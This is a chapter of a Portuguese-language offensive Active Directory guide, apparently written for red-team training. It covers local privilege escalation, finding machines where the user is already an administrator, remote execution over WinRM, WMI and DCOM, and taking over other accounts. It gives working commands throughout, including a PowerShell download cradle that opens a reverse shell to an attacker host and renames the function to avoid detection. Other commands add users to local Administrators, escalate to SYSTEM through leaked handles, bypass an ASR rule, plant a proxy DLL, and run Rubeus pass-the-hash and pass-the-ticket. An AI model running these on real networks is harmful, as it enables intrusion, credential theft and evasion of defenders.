# 14. Ganhando e usando acesso a máquinas

## Por que ser administrador local importa

Um usuário comum de domínio consegue ler o diretório, mas quase nada **dentro** de uma máquina. Ser administrador local é o que destrava a segunda pergunta do ciclo.

| Para fazer isto... | ...é preciso ser administrador local |
|---|---|
| Ler credenciais de outras sessões | Sim |
| Ler os segredos do sistema (SAM, LSA Secrets) | Sim |
| Agir na rede como a **conta da máquina** | Sim |
| Injetar um ticket em um processo novo | Sim |
| Desligar proteções locais | Sim |

Há duas formas de chegar lá: **subir** na máquina onde você já está, ou **descobrir** uma máquina onde você já é administrador.

## Subindo: famílias de escalação local

<figure><img src="../../.gitbook/assets/ad-fig-71.svg" alt="As famílias de escalação local. Em todas, um componente privilegiado confia em algo que o usuário comum controla"><figcaption><p>As famílias de escalação local. Em todas, um componente privilegiado confia em algo que o usuário comum controla</p></figcaption></figure>

Todas têm a mesma forma: **um processo privilegiado usa algo que você, sem privilégio, consegue alterar**. Achar a escalação é achar esse "algo".

{% code title="O caso clássico — caminho de serviço sem aspas" %}
```
Serviço configurado para executar:   C:\Program Files\Acme Agent\agent.exe     ← sem aspas

O Windows tenta, nesta ordem:        C:\Program.exe
                                     C:\Program Files\Acme.exe               ← se a pasta for gravável...
                                     C:\Program Files\Acme Agent\agent.exe

Um executável plantado em "C:\Program Files\Acme.exe" roda com a conta do serviço na próxima inicialização.
```
{% endcode %}

Há ferramentas que verificam todas essas famílias de uma vez (PowerUp, PrivescCheck, winPEAS). O custo: dezenas de verificações conhecidas em sequência **são** um comportamento reconhecível.

### Na prática: procurar caminhos de escalação local

As três ferramentas fazem o mesmo levantamento. O **PowerUp** e o **PrivescCheck** são scripts PowerShell públicos: carregam-se por dot sourcing e chama-se a função principal. O **winPEAS** é um binário, e portanto passa pelo carregador (capítulo [12](../as-defesas/operando-sob-defesa.md)).

```powershell
. .\PowerUp.ps1
Invoke-AllChecks
. .\PrivescCheck.ps1
Invoke-PrivescCheck
# sem cores, com a saída gravada em out.txt
winPEASx64.exe notcolor log
```

{% code title="Um achado do PowerUp — caminho de serviço sem aspas, em pasta gravável" %}
```
[*] Checking for unquoted service paths...
ServiceName    : AcmeAgent
Path           : C:\Servicos\Acme Agent\agent.exe -service
ModifiablePath : @{ModifiablePath=C:\Servicos; IdentityReference=BUILTIN\Users; Permissions=AppendData/AddSubdirectory}
StartName      : LocalSystem
```
{% endcode %}

O PowerUp traz também funções de abuso para o que encontra. Para um serviço que o usuário comum consegue alterar, uma delas põe a conta indicada no grupo de administradores locais:

```powershell
Invoke-ServiceAbuse -Name 'AcmeAgent' -UserName 'br\ana' -Verbose
```

A entrada no grupo só vale depois de sair e entrar de novo na sessão. Nenhuma das três ferramentas é discreta: a diferença entre elas é de formato de saída, não de rastro. Com um palpite de qual família procurar, uma verificação manual e pontual chama muito menos atenção.

## Um caso em detalhe: handles herdados

Este caso vale o detalhe porque ensina um conceito do Windows que reaparece em outros contextos.

Um **handle** é a referência que um processo tem para um objeto do sistema: um arquivo, uma chave de registro, **outro processo**. Cada handle carrega uma **máscara de acesso**: o que o portador pode fazer com aquele objeto.

Quando um processo cria um filho, pode pedir que os handles marcados como herdáveis sejam **copiados para o filho**. Essa cópia **não repete a verificação de permissão**: o filho recebe o handle com os mesmos poderes, sejam quais forem os privilégios dele.

<figure><img src="../../.gitbook/assets/ad-fig-72.svg" alt="Um serviço privilegiado abre um handle poderoso e depois cria um filho sem privilégio que o herda"><figcaption><p>Um serviço privilegiado abre um handle poderoso e depois cria um filho sem privilégio que o herda</p></figcaption></figure>

O filho, sem privilégio nenhum, passa a segurar uma referência de controle total sobre um processo do sistema. Com ela, cria um processo novo que herda a identidade desse processo.

O padrão a procurar: **um processo de usuário comum que tem um handle herdável para um processo privilegiado, com máscara de acesso ampla**. Ferramentas de inspeção de processos mostram isso, e há utilitários que procuram e exploram automaticamente.

### Na prática: achar e explorar um handle herdado

O `LeakedHandlesFinder.exe` é um utilitário que percorre os processos da máquina à procura exatamente desse padrão e diz, de cada handle, se ele é explorável. Sem parâmetros, só lista. Com `-a`, tenta a exploração sozinho e, quando consegue, abre um prompt de comando como SYSTEM.

```powershell
LeakedHandlesFinder.exe
LeakedHandlesFinder.exe -a
# no prompt SYSTEM que se abre: torna o acesso permanente
net localgroup Administrators BR\ana /add
```

{% code title="Um handle explorável, na listagem" %}
```
==[PID 4360 MEDIUM_INTEGRITY acme-painel.exe]=====
  Handle type      : Process (0x110)
  Granted access   : 0x1fffff                ← controle total sobre o processo apontado
  Name             : HandleProcessPid(692)      ← o PID do processo privilegiado
  Exploitability   : Exploitable Handle
```
{% endcode %}

Como nas outras escalações, a entrada no grupo de administradores só aparece em uma sessão nova. Para ver o mesmo à mão, uma ferramenta de inspeção como o Process Hacker mostra, na aba de handles do processo sem privilégio, os handles herdáveis em destaque, com o tipo e o acesso concedido.

## Aplicações que executam comandos por projeto

Nem todo acesso vem do sistema operacional. Algumas aplicações existem para **executar comandos**: servidores de integração contínua, ferramentas de implantação, agendadores, consoles de gerenciamento.

Nelas, quem pode configurar uma tarefa executa código **com a conta sob a qual a aplicação roda**, que costuma ser privilegiada no servidor. Não há exploração: é o uso normal do produto. O que falha é o controle de quem pode usá-lo, e são comuns senhas iguais ao nome do usuário e contas padrão nunca trocadas.

{% hint style="info" %}
**Exemplo**

Um servidor de integração contínua permite que qualquer usuário com o papel de "configurar builds" acrescente um passo de linha de comando a um projeto. Esse passo roda no servidor, com a conta do serviço. Um usuário de build com senha fraca é, na prática, um administrador daquele servidor.
{% endhint %}

### Na prática: transformar a execução de comandos em um shell

Quando a aplicação executa **uma linha** por vez, o caminho usual é fazê-la abrir um shell reverso: um script PowerShell que se conecta de volta à sua máquina e passa a receber comandos. Um script público muito usado para isso é o `Invoke-PowerShellTcp`, do projeto Nishang. Na sua máquina fica um listener, como o `netcat` (ou o `powercat`, o equivalente em PowerShell).

```powershell
# na sua máquina: espera a conexão na porta 443
nc64.exe -lvp 443
# a linha entregue à aplicação
powershell.exe iex (iwr http://<seu servidor>/Invoke-PowerShellTcp.ps1 -UseBasicParsing);Power -Reverse -IPAddress <seu IP> -Port 443
```

Repare no nome `Power`: a função do script foi renomeada, porque o nome original é reconhecido. A chamada pode vir depois do cradle, como acima, ou já escrita na última linha do arquivo. Nesse segundo caso usa-se o cradle completo do capítulo [12](../as-defesas/operando-sob-defesa.md), com os dois bypasses na frente. Conectado o shell, `$env:username` e `$env:computername` dizem quem você é e onde está.

## Descobrindo: onde eu já sou administrador?

São duas perguntas diferentes, e é comum confundi-las:

| Pergunta | Como se responde | Custo |
|---|---|---|
| **Onde a minha identidade atual é administradora?** | Pegar a lista de computadores e **tentar** uma operação administrativa em cada um | Uma conexão por máquina |
| **Onde há sessão de alguém privilegiado?** | Pegar os membros do grupo alvo e **listar sessões** em cada computador | Uma conexão por máquina; em sistemas recentes, exige ser administrador do alvo |

As duas são barulhentas se feitas contra todo o domínio. A alternativa barata é **raciocinar antes de testar**:

<figure><img src="../../.gitbook/assets/ad-fig-73.svg" alt="Deduzir o acesso pelo diretório, antes de sair testando máquina por máquina"><figcaption><p>Deduzir o acesso pelo diretório, antes de sair testando máquina por máquina</p></figcaption></figure>

Quando o acesso vem de uma cadeia (você administra a máquina A, onde está a credencial de alguém que administra a máquina B), fala-se em **administrador local derivado**: um acesso que não aparece em nenhuma lista, mas existe.

Lembre do capítulo [2](../como-o-ad-funciona/group-policy.md): quem é administrador local quase nunca está definido na máquina; está em uma GPO. E do capítulo [3](../como-o-ad-funciona/permissoes.md): se você não está no grupo certo, talvez **controle** o grupo certo.

### Na prática: testar onde a identidade atual é administradora

A dedução pelo diretório usa os comandos dos capítulos [1](../como-o-ad-funciona/o-diretorio.md) a 3 (grupos recursivos, grupos locais definidos por GPO, ACLs). Quando ela não responde, resta testar. Os testes abaixo fazem a mesma coisa, buscar a lista de computadores no DC e tentar uma operação administrativa em cada um, e diferem só no canal.

```powershell
. .\Find-PSRemotingLocalAdminAccess.ps1
# script avulso: testa por WinRM
Find-PSRemotingLocalAdminAccess -Domain br.acme.local -Verbose
# função do PowerView: testa por SMB e RPC
Find-LocalAdminAccess -Verbose
```

Há ainda o `Find-WMILocalAdminAccess.ps1`, que testa por WMI. As versões por WinRM e por WMI existem para quando as portas de SMB e RPC estão bloqueadas, e a por WinRM tem uma vantagem a mais: o que ela encontra é justamente onde o canal preferido de execução funciona. O teste usa a identidade **de rede** da sessão. Para testar outra conta, rode-o de dentro de um processo criado com a identidade dela (capítulo [4](../como-o-ad-funciona/credenciais-e-sessoes-de-logon.md)).

### Na prática: procurar sessões de contas privilegiadas

```powershell
# PowerView: sessões de Domain Admins, o padrão
Find-DomainUserLocation -Verbose
Find-DomainUserLocation -UserGroupIdentity "<outro grupo>"
# testa também se você é administrador ali
Find-DomainUserLocation -CheckAccess
# só servidores de arquivos, onde muita gente se conecta
Find-DomainUserLocation -Stealth
. .\Invoke-SessionHunter.ps1
Invoke-SessionHunter -NoPortScan -RawResults -Targets .\servidores.txt | select Hostname,UserSession,Access
```

O `Find-DomainUserLocation` pega no DC os membros do grupo e a lista de computadores, e pergunta a cada máquina quem está conectado. Em sistemas recentes essa pergunta exige ser administrador do alvo. O `Invoke-SessionHunter`, outro script público, contorna a exigência lendo o registro remoto de cada máquina, e a coluna `Access` da saída já informa se a sua identidade é administradora ali. A forma discreta é a da última linha: um arquivo com poucos alvos escolhidos, sem os Domain Controllers, em vez do domínio inteiro.

## Os canais de execução remota

Ser administrador de uma máquina remota só serve se houver um canal para executar comandos nela.

| Canal | Porta | Característica |
|---|---|---|
| **WinRM** (gerenciamento remoto) | 5985 / 5986 | Habilitado por padrão em servidores. É o canal preferido em operações discretas |
| **SMB + serviço** (estilo PsExec) | 445 | Cria um serviço no destino: muito visível |
| **WMI** | 135 + portas dinâmicas | Cria processos remotamente |
| **DCOM** | 135 + portas dinâmicas | Aciona objetos COM remotos |
| **RDP** | 3389 | Sessão gráfica: deixa credenciais no destino |

O WinRM é o favorito por três razões: já vem ligado em servidores, é o meio normal de administração (então o tráfego não destoa) e a sessão chega **com privilégio elevado**.

Sobre o WinRM há duas formas de uso, com rastros diferentes:

<figure><img src="../../.gitbook/assets/ad-fig-74.svg" alt="O mesmo canal, dois clientes. O segundo não passa pelo motor do PowerShell no destino"><figcaption><p>O mesmo canal, dois clientes. O segundo não passa pelo motor do PowerShell no destino</p></figcaption></figure>

```powershell
# shell interativo, com os tickets da sessão
winrs -r:<servidor> cmd
# um comando só, sem abrir shell
winrs -r:<servidor> cmd /c "set computername && set username"
# conta local do destino
winrs -r:<servidor> -u:.\administrator -p:<senha> cmd
# conta de domínio, inclusive de outro domínio
winrs -r:<servidor> -u:<domínio\usuário> -p:<senha> "<comando>"
```

Sem credenciais explícitas, o comando usa a identidade de rede da sessão atual (os seus tickets). O `.\` antes do nome indica uma conta **local** do destino. Omitindo o `-p:`, o `winrs` pede a senha na hora, e ela não fica na linha de comando.

{% hint style="warning" %}
**Rastro**

O `winrs` escapa dos logs do PowerShell no destino, mas não é invisível: a conexão continua sendo uma autenticação de rede, e um sensor de identidade nos Domain Controllers pode sinalizá-la.
{% endhint %}

### Na prática: usar o PowerShell Remoting, um para um e um para muitos

Os cmdlets já vêm no Windows. `Enter-PSSession` abre uma sessão interativa; `New-PSSession` cria uma sessão com estado, para reutilizar; `Invoke-Command` executa em uma ou em muitas máquinas, em paralelo.

```powershell
# interativa
Enter-PSSession -ComputerName srv-files.br.acme.local
# com estado: o que uma chamada cria, a seguinte enxerga
$sess = New-PSSession -ComputerName srv-files
Invoke-Command -Session $sess -ScriptBlock {$env:username}
# um para muitos
Invoke-Command -ScriptBlock {Get-Process} -ComputerName (Get-Content <lista de servidores>)
# um script local, executado lá
Invoke-Command -FilePath <script.ps1> -ComputerName (Get-Content <lista de servidores>)
# uma função da sua sessão, executada lá
Invoke-Command -ScriptBlock ${function:<função já carregada aqui>} -ComputerName <servidor>
```

Com outra conta, monta-se um objeto de credencial e passa-se em `-Credential`. E para conectar por **endereço IP**, onde o Kerberos não se aplica, é preciso antes incluir o destino na lista de hosts confiáveis do cliente (em um PowerShell elevado) e pedir a negociação com as credenciais da sessão:

```powershell
$senha = ConvertTo-SecureString '<senha>' -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential ("<domínio\usuário>", $senha)
$sess = New-PSSession -ComputerName <servidor> -Credential $cred
Set-Item WSMan:\localhost\Client\TrustedHosts * -Force
Enter-PSSession <IP do servidor> -Authentication NegotiateWithImplicitCredential
```

### Na prática: executar por WinRM sem `winrs` e sem PowerShell

O `WSMan-WinRM` é um binário público que usa um objeto COM do próprio Windows (`WSMan.Automation`) para pedir, por WinRM, a criação de um processo no destino pela classe WMI `Win32_Process`. A versão usada aqui foi modificada para devolver a saída do comando e aceitar credenciais explícitas. É uma alternativa para quando `winrs.exe` e sessões de PowerShell chamariam atenção.

```powershell
# com os tickets da sessão
WSMan-WinRM.exe srv-files "set computername"
# com usuário e senha
WSMan-WinRM.exe srv-files "set computername" .\administrator <senha>
# com o caminho de uma exclusão de ASR no fim da linha
WSMan-WinRM.exe srv-sql "cmd /c set username <pasta excluída da regra>"
```

Se o comando roda e devolve a saída, a identidade usada é administradora do destino. A terceira linha existe porque a criação do processo passa por WMI, e a regra ASR do capítulo [11](../as-defesas/o-que-as-defesas-enxergam.md) que barra processos criados por PsExec e por WMI se aplica: acrescentar ao fim da linha de comando um caminho que esteja nas exclusões da regra é o desvio conhecido. Nesse modo a saída nem sempre volta, e o jeito é redirecioná-la para um arquivo em um compartilhamento seu.

## O double hop, na prática

O capítulo [4](../como-o-ad-funciona/credenciais-e-sessoes-de-logon.md) explicou por que uma sessão remota não leva as suas credenciais consigo. Na prática, isso aparece assim: você entra em um servidor, tenta acessar um terceiro de dentro dele, e é negado.

| Solução | Como funciona |
|---|---|
| **Voltar e abrir outra sessão** | Em vez de saltar de dentro do servidor, crie na sua máquina uma sessão já com a identidade certa e vá direto |
| **Passar credenciais explícitas** | Informar usuário e senha no comando executado de dentro |
| **Pedir tickets lá dentro** | Se há um TGT daquela conta no servidor, usá-lo para obter o ticket necessário |
| **Delegação** | A solução oficial, quando está configurada (capítulo [6](../como-o-ad-funciona/delegacao-kerberos.md)) |

### Na prática: reconhecer o double hop e passar por ele

```powershell
# 1º salto: funciona, com os seus tickets
winrs -r:srv-web cmd
# 2º salto, de dentro do srv-web: acesso negado
dir \\srv-files\c$
# com credenciais explícitas: funciona
winrs -r:srv-files -u:br\bruno -p:<senha> cmd
```

A terceira linha é a segunda solução da tabela, e só serve quando se tem a senha. Para a primeira, abre-se na sua máquina um processo com a identidade certa (o bloco "virar outra conta", no fim do capítulo) e vai-se direto ao destino final. Para a terceira, os comandos de tickets estão no capítulo [5](../como-o-ad-funciona/kerberos.md).

## Agindo como alguém que já está logado

Às vezes você é administrador de uma máquina onde **outro usuário tem sessão aberta**, e quer fazer algo que só funciona no contexto dele (ler arquivos protegidos para ele, por exemplo), sem saber a senha.

O Windows tem um mecanismo que permite isso: certos componentes COM podem ser **ativados na sessão de outro usuário** e são executados **com a identidade daquele usuário**.

<figure><img src="../../.gitbook/assets/ad-fig-75.svg" alt="Ativação entre sessões. O componente é criado na sessão do alvo e roda com a identidade dele"><figcaption><p>Ativação entre sessões. O componente é criado na sessão do alvo e roda com a identidade dele</p></figcaption></figure>

Só são alvos os componentes configurados para rodar como "usuário interativo", e fica-se limitado ao que o componente faz. Uma técnica pública usa um que, ao ser criado, carrega uma biblioteca de um caminho fixo: plantando ali uma biblioteca própria, obtém-se execução na sessão do alvo.

A biblioteca plantada costuma ser uma **DLL proxy**: ela repassa todas as funções para a biblioteca original, para o programa continuar funcionando, e executa o código extra. É o mesmo princípio do sequestro de DLL usado em escalação local.

### Na prática: executar na sessão de outro usuário

O `DCOMRunAs` é um binário público que faz a ativação entre sessões. O componente que ele ativa é o `PhotoAcqHWEventHandler`, identificado pelo GUID do comando abaixo: ao ser criado, esse componente executa o `rundll32.exe` com uma lista fixa de bibliotecas, entre elas `C:\Program Files\Windows Photo Viewer\VERSION.dll`. Planta-se ali a DLL proxy, descobre-se o número da sessão do alvo e dispara-se a ativação.

```powershell
# 1. planta a DLL proxy
echo F | xcopy VERSION.dll "\\srv-web\C$\Program Files\Windows Photo Viewer\VERSION.dll" /Y
# 2. lista as sessões do servidor
qwinsta /server:srv-web
# 3. ativa o componente naquela sessão
DCOMRunAs.exe <nº da sessão> 00F2B433-44E4-4D88-B2B0-2698A0A91DBA srv-web
```

{% code title="A sessão do alvo, na resposta do qwinsta" %}
```
 SESSIONNAME       USERNAME        ID  STATE
 services                           0  Disc
 console                            1  Conn
                   carla            2  Disc      ← desconectada, mas ainda aberta: serve
```
{% endcode %}

A ativação pode levar alguns minutos. Se o servidor tiver controle de aplicação, a DLL também precisa caber em uma regra (capítulo [12](../as-defesas/operando-sob-defesa.md)). O ganho de discrição está em quem inicia o `rundll32.exe`: um componente do sistema, e não um prompt de comando, o que se parece com o funcionamento normal do Windows.

## Assumindo uma identidade

Resumo de como "virar" outra conta a partir do que você tem:

| Você tem | O que fazer | Capítulo |
|---|---|---|
| A **senha** | Converter em chave AES, ou criar um processo com identidade de rede | 4 |
| A **chave AES** ou o hash | Pedir um TGT como a conta (Overpass-the-Hash) | 5 |
| Um **ticket** | Injetá-lo na sessão (Pass-the-Ticket) | 5 |
| Um **certificado** | Autenticar por PKINIT e receber um TGT | 8 |
| Uma **conta local** do destino | Informá-la diretamente no canal remoto | — |
| **Escrita** sobre a conta | Shadow Credentials | 8 |
| **Escrita** sobre um computador | RBCD | 6 |

### Na prática: virar outra conta com o que se tem

As conversões mais usadas, uma por linha. Os detalhes de cada uma estão nos capítulos indicados na tabela.

```powershell
# senha → processo com a identidade de rede da conta
runas /user:br\bruno /netonly cmd
# senha → chave AES
Rubeus.exe hash /user:bruno /password:<senha> /domain:br.acme.local
# chave → TGT em um processo novo
Rubeus.exe asktgt /user:bruno /aes256:<chave> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
# ticket → sessão atual
Rubeus.exe ptt /ticket:<ticket em base64 ou arquivo>
# confere quem você é na rede
klist
```

A terceira linha precisa de um prompt elevado. No processo que se abre, o nome de usuário local continua o seu: o que mudou foi a identidade **de rede**, e é o `klist` que a mostra. É desse processo que se parte para testar acessos (`Find-PSRemotingLocalAdminAccess`) e para entrar nas máquinas (`winrs`).

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

Administrador local é o que permite ler as credenciais de uma máquina. Chega-se lá explorando algo que um processo privilegiado confia e você controla, ou descobrindo, de preferência pelo diretório, onde você já tem esse acesso.
{% endhint %}
